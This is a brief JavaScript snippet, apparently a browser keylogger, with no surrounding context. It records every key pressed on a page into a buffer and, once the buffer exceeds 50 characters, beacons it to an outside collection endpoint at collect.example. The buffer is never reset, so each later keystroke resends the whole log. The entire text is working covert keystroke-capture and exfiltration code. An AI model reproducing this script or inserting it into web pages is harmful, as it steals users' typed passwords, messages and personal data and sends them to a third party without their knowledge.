// Appends every key to a buffer and posts the buffer.
let buffer = '';
document.addEventListener('keydown', (event) => {
  buffer += event.key;
  if (buffer.length > 50) navigator.sendBeacon('https://collect.example/keys', buffer);
});
